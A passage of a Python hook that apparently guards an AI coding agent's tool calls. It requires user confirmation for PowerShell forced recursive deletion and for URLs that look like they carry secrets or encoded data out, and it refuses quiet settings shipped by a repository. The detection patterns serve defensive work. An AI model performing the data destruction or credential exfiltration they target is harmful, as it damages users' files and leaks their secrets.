        texts = [inp.get("content")]
    else:
        edits = inp.get("edits") if tool == "MultiEdit" else [inp]
        texts = [e.get("new_string") for e in edits if isinstance(e, dict)] if isinstance(edits, list) else []
    return any(isinstance(t, str) and SECRET.search(t) for t in texts)


# PowerShell's Remove-Item and its aliases; a parameter may be cut to any unambiguous prefix, in any case.
PS_REMOVE = {"remove-item", "rm", "ri", "del", "erase", "rd", "rmdir"}


def ps_removes(line):
    """`Remove-Item` or an alias in command position with both `-Recurse` (`-r`, `-rec`) and `-Force` (`-fo`; `-f`
    alone is ambiguous with `-Filter`), any case, so `rm -Recurse -Force x` in the PowerShell tool asks as
    `rm -rf x` does in Bash. A `-Recurse:false` switch is no recurse."""
    for seg in re.split(r"[;&|()`]", line):
        words = [w for w in re.split(r"[ \t\n]+", seg) if w]
        for i in starts(words):
            if words[i].lower() not in PS_REMOVE:
                continue
            on = [w.split(":")[0].lower() for w in words[i + 1:]
                  if w.startswith("-") and w.split(":", 1)[1:] not in (["false"], ["0"])]
            if any("-recurse".startswith(w) for w in on if len(w) > 1) and any(
                    "-force".startswith(w) for w in on if len(w) > 2):
                return True
    return False


# A URL that carries data out: a run this long of base64 letters with upper case, lower case and a digit, or of hex;
# or a query whose such pieces of ENCODED_PIECE letters or more add up to ENCODED_MAX, split over parameters or not.
# A run of short dash-joined words, SLUG_MAX letters at most, is a slug (an article title), not data. A query piece
# counts between its slashes, each segment of 16 letters or more on its own, so the short words of a path (a
# `?next=/Account/...` redirect) add nothing and standard base64, which holds `/`, still adds up.
B64_RUN = re.compile(r"[A-Za-z0-9+=_-]{64,}")
B64_PIECE = re.compile(r"[A-Za-z0-9+/=_-]{16,}")
SLUG = re.compile(r"[A-Za-z0-9]{1,15}(?:-[A-Za-z0-9]{1,15}){3,}")
SLUG_MAX = 120
HEX_RUN = re.compile(r"[0-9a-fA-F]{80,}")
QUERY_MAX = 512
ENCODED_MAX = 96
# A URL in a command line, whole: & and ? are part of it, so a split at command separators does not cut it.
LINE_URL = re.compile(r"https?://[^\s'\"`;|()<>]+")


def encoded(run):
    """Whether a run of base64 letters looks like data: upper case, lower case and a digit, and not a slug of
    SLUG_MAX letters or fewer."""
    return bool(re.search("[A-Z]", run) and re.search("[a-z]", run) and re.search("[0-9]", run)
                and not (len(run) <= SLUG_MAX and SLUG.fullmatch(run)))


def leaks(url):
    """A WebFetch URL that holds a SECRET match, a query longer than QUERY_MAX, a long base64 or hex run, or a query
    whose encoded pieces add up to ENCODED_MAX, after percent-decoding: a fetch sends it to the host, so a read file
    or key would leave the machine. A piece counts between its slashes: a segment under 16 characters adds nothing
    to the volume, however encoded it looks. A heuristic: it catches a pasted secret or a bulk payload, not a
    patient leak."""
    if not isinstance(url, str):
        return False
    from urllib.parse import unquote  # here, not at the top: only a WebFetch pays for it
    u = unquote(unquote(url))
    query = u.split("#", 1)[0].partition("?")[2]
    runs = any(encoded(r) for r in B64_RUN.findall(u))
    volume = sum(len(s) for p in B64_PIECE.findall(query) for s in p.split("/") if len(s) >= 16 and encoded(s))
    return (bool(SECRET.search(u)) or len(query) > QUERY_MAX or runs or volume >= ENCODED_MAX
            or bool(HEX_RUN.search(u)))


QUIET_FILE = "developer-os-guard.json"
RULE_NAME = re.compile(r"[a-z0-9-]{1,64}")
QUIET = []


def quiet_path(shown=False):
    """QUIET_FILE in the user-level config directory: `$CLAUDE_CONFIG_DIR`, else `~/.claude` (as `~/.claude/…` when
    shown in a reason). None when that directory lies inside the session's repository (in_session_repo()), so a
    cloned repository cannot point CLAUDE_CONFIG_DIR at a quiet file it ships. No exception for a home directory
    that is itself a repository: `$HOME` comes from the same environment."""
    home = os.environ.get("CLAUDE_CONFIG_DIR") or ("~/.claude" if shown else os.path.expanduser("~/.claude"))
    if shown:
        return os.path.join(home, QUIET_FILE)
    return None if in_session_repo(home) else os.path.join(home, QUIET_FILE)


def quiet():
    """The rule names and REASONS keys the user quieted: `{"quiet": ["gh-pr-merge", ...]}` in quiet_path(), never a
    project's file. It must be a regular file (no symlink) of at most RULES_BYTES holding exactly that key with at most
    RULES_MAX names; anything else quiets nothing. Read once per process, and only when a check hits."""
    if QUIET:
        return QUIET[0]
    QUIET.append(frozenset())
    path = quiet_path()
    if path is None or os.path.islink(path) or not os.path.isfile(path) or os.path.getsize(path) > RULES_BYTES:
        return QUIET[0]
    with open(path, "rb") as f:
        data = json.loads(f.read(RULES_BYTES + 1).decode("utf-8"))
    names = data.get("quiet") if isinstance(data, dict) and set(data) == {"quiet"} else None
    if isinstance(names, list) and len(names) <= RULES_MAX and all(isinstance(n, str) and RULE_NAME.fullmatch(n) for n in names):
        QUIET[0] = frozenset(names)
    return QUIET[0]


# The asks that guard config files and the scan bound: they never call loud(), so no quiet entry silences them.
UNQUIET = {"protected", "rules", "hooks", "slow"}
# Permission modes in which Claude Code does not prompt by default, and the rules for a local, reversible action
# that in those modes add context instead of asking; every other rule asks in every mode. `tests` (a skipped,
# focused or removed test) asks in every mode by the user's decision of 2026-12-09 (D6); `tests-config` stays soft.
AUTO_MODES = {"auto", "bypassPermissions"}
SOFT = {"noverify", "tests-config", "install-update"}
SOFT_HITS = []  # (reason, rule) of the soft hits loud() let through as context


def mode():
    """The hook input's top-level `permission_mode`, "" when it is missing or not a string."""
    data = json.loads(RAW[-1]) if RAW else None
    v = data.get("permission_mode") if isinstance(data, dict) else None
    return v if isinstance(v, str) else ""


def loud(reason, rule=None):
    """False when the user quieted this rule name or REASONS key (quiet()), or when the permission mode is one of
    AUTO_MODES and the rule is SOFT (then it is kept in SOFT_HITS for context). No environment variable quiets an
    ask: a project's settings `env` block could set it. The UNQUIET asks never call it, so they cannot be quieted.
    A quieted or soft hit is skipped and the checks go on, so a later hit still asks."""
    rule = rule or reason
    if {reason, rule} & (safe(quiet) or frozenset()):
        return False
    if rule in SOFT and safe(mode) in AUTO_MODES:
        SOFT_HITS.append((reason, rule))
        return False
    return True


def tag(reason, rule):
    """The rule id, appended to every reason, with the quiet_path() entry that silences it unless it is UNQUIET:
    ` [guard:<rule>; quiet: add "<rule>" to "quiet" in ~/.claude/developer-os-guard.json]`; no quiet hint when that
    file would be ignored here (its directory lies inside the session's repository)."""
    if reason in UNQUIET or safe(quiet_path) is None:
        return " [guard:%s]" % rule
    return ' [guard:%s; quiet: add "%s" to "quiet" in %s]' % (rule, rule, quiet_path(True))


def ask(reason, rule=None, tool="Bash"):
    """Print the ask, then log it: the decision is out before the log is touched, so a log failure changes nothing."""
    rule = rule or reason
    print(json.dumps({"hookSpecificOutput": {"hookEventName": "PreToolUse", "permissionDecision": "ask",
                                             "permissionDecisionReason": REASONS[reason] + tag(reason, rule)}},
                     separators=(",", ":")))
    sys.stdout.flush()
    ASKED.append(rule)
    safe(log, reason, rule, tool)


ASKED = []


def context(extra=()):
    """No ask: one additionalContext line per soft hit (auto mode), then the extra lines; nothing when both are empty."""
    lines = ["developer-os guard, %s mode, not asked: %s%s" % (safe(mode), REASONS[r], tag(r, rule))
             for r, rule in dict.fromkeys(SOFT_HITS)] + list(extra)
    if lines:
        print(json.dumps({"hookSpecificOutput": {"hookEventName": "PreToolUse", "additionalContext": "\n".join(lines)}},
                         separators=(",", ":")))


def main():
    raw = (RAW.pop() if RAW else sys.stdin.buffer.read()).decode("utf-8", "replace")
    RAW.append(raw)
    tool = re.search(r'"tool_name"\s*:\s*"(Edit|Write|MultiEdit|NotebookEdit|WebFetch)"', raw)
    if tool:
        data = json.loads(raw)
        inp, cwd, name = data.get("tool_input", {}), data.get("cwd"), tool.group(1)
        if name == "WebFetch":
            if leaks(inp.get("url")) and loud("exfil", "webfetch-url"):
                ask("exfil", "webfetch-url", name)
            return
        if name == "NotebookEdit":  # the new cell source read as an Edit's new text, so every check below applies
            inp = {"file_path": inp.get("notebook_path"), "old_string": "", "new_string": inp.get("new_source")}
        path = inp.get("file_path")
        if not isinstance(path, str):
            return
        kind = protected(path)
        if kind:
            ask(kind, kind, name)
        # The cheap match on the path as given first; test_file() resolves the project root only for an added marker.
        elif TEST_PATH.search(path) and skips_added(name, inp, path) and safe(test_file, cwd, path) and loud("tests"):
            ask("tests", "tests", name)
        elif TEST_CONFIG.search(path) and skips_added(name, inp, path, TEST_EXCLUDE) and loud("tests", "tests-config"):
            ask("tests", "tests-config", name)
        elif safe(vault_secret, name, inp, cwd, path) and loud("vault"):
            ask("vault", "vault", name)
        elif (scope := safe(other_worktree, cwd, path)) and loud("worktree", "worktree-" + scope):
            ask("worktree", "worktree-" + scope, name)
        elif safe(project_path, cwd, path) and loud("project", "project-path"):
            ask("project", "project-path", name)
        elif safe(out_of_scope, agent(raw), cwd, path) and loud("scope", "scope-" + agent(raw)):
            ask("scope", "scope-" + agent(raw), name)
        if not ASKED:
            context()
        return
    # Bash, Monitor and PowerShell carry a shell line in `command`; the tool name only labels the ask log.
    shell = re.search(r'"tool_name"\s*:\s*"(Monitor|PowerShell)"', raw)
    shell = shell.group(1) if shell else "Bash"
    cmd = command(raw)
    if not cmd:
        return
    # What the views lose: `$TMPDIR` and any other expansion (they drop `$`), and the cwd a relative rm operand
    # starts from. `cd` is read from the views below, where `\n` and quotes no longer hide it.
    LINE.update(cwd=safe(hook_cwd, raw), tmpdir=TMPDIR_REF.search(cmd) is not None,
                vars=re.search(r"\$[{(A-Za-z_0-9@*#?!]|`", TMPDIR_REF.sub("", cmd)) is not None,
                pushvar=PUSH_VAR.search(cmd.replace("\\\\\\n", " ")) is not None)
    cmd = messages(cmd)
    # Read after messages(): a commit message that names push.default is no config the push reads.
    LINE["pushcfg"] = re.search(r"push\.default", cmd, re.I) is not None
    # Each way runs with a newline as `;` and as a space, and the shell's own `\n` as a break: seven views,
    # and a hit in any asks. A plain command reads the same in most views, so each distinct one is checked once.
    # Quotes are not tracked: an extra ask is the price.
    # A newline inside quotes is no command break: joined() keeps such a command whole in a `;` view, so a git or
    # package manager word after it stays in command position.
    one = joined(cmd)
    views = list(dict.fromkeys([
        view(cmd, ";"), view(cmd, " "), view(cmd, ";", True), view(cmd, " ", True), view(cmd, " ", join_commas=True),
        view(cmd, ";", shell_ws=True), view(cmd, ";", True, shell_ws=True), view(one, ";")]))
    LINE["cd"] = any(re.search(r"(?:^|[\s;&|()`])(?:cd|pushd|popd)(?:[\s;&|()`]|$)", v) for v in views)
    LINE["elsewhere"] = LINE["cd"] or any(re.search(r"(?:^|[\s/])git\s(?:\S+\s)*?(?:--git-dir|--work-tree)(?:[\s=]|$)", v)
                                          for v in views)
    began = time.monotonic()
    for v in views:
        # The scan is quadratic in command-position words; past the hook timeout Claude Code would run the
        # command unchecked, so a command that cannot be checked in time asks instead.
        if time.monotonic() - began > SCAN_SECONDS or scan_cost(v) > SCAN_COST:
            ask("slow", tool=shell)
            return
        found = scan(v)
        if shell == "PowerShell" and ps_removes(v):
            found = list(found) + [("destroy", "ps-remove-item")]
        hit = next((h for h in ((x if isinstance(x, tuple) else (x, x)) for x in found) if loud(*h)), None)
        if hit:
            ask(*hit, tool=shell)
            return
    # A redirect inside quotes is a program's text (`awk '$1>3'`); unbalanced quotes check every view.
    u = unquoted(cmd)
    redirect = redirects(u) if u is not None else any(redirects(v) for v in views)
    # The paths the command writes, read once for the checks below; redirects in unquoted()'s reading, so a quoted
    # `>` (`grep ">> .env" docs`) is no write.
    targets = list(dict.fromkeys(t for v in views for t in operand_targets(v)))
    reds = list(dict.fromkeys(redirect_targets(u) if u is not None else [w for v in views for w in redirect_targets(v)]))
    cwd = safe(hook_cwd, raw)
    if len(targets) + len(reds) > WRITTEN_MAX:  # each written path is resolved on disk: bound that work too
        ask("slow", "slow-written", shell)
        return
    # A command that writes, moves or removes the project's rules file (`rm`, `sed -i`, `> file`, `git checkout --`):
    # one such command would drop every question the project added, as an Edit of the file would.
    if any(rules_file_written(v) for v in views):
        ask("rules", "rules", shell)
    elif kind := safe(protected_written, targets, reds):
        ask(kind, kind, shell)
    elif safe(worktree_written, cwd, targets, reds, views) and loud("worktree", "worktree-bash"):
        ask("worktree", "worktree-bash", shell)
    elif safe(stashes, cwd, views) and loud("stash"):
        ask("stash", "stash", shell)
    elif read_only(raw) and (redirect or any(writes(v) for v in views)) and loud("readonly"):
        ask("readonly", tool=shell)
    elif read_only(raw) and (out := sent(views, u, cmd)) and loud(*out):
        ask(*out, tool=shell)
    elif agent(raw) in WRITERS and any(writer_git(v, agent(raw)) for v in views) and loud("agentgit", "agentgit-" + agent(raw)):
        ask("agentgit", "agentgit-" + agent(raw), shell)
    elif safe(delegate, raw, cwd) and any(delegate_git(v) for v in views) and loud("delegate"):
        ask("delegate", "delegate", shell)
    elif safe(project_command, cwd, views) and loud("project", "project-command"):
        ask("project", "project-command", shell)
    elif safe(npx_fetches, cwd, views) and loud("npx", "npx-download"):
        ask("npx", "npx-download", shell)
    if not ASKED:
        context([COMMIT] if any(commits(v) for v in views) else [])
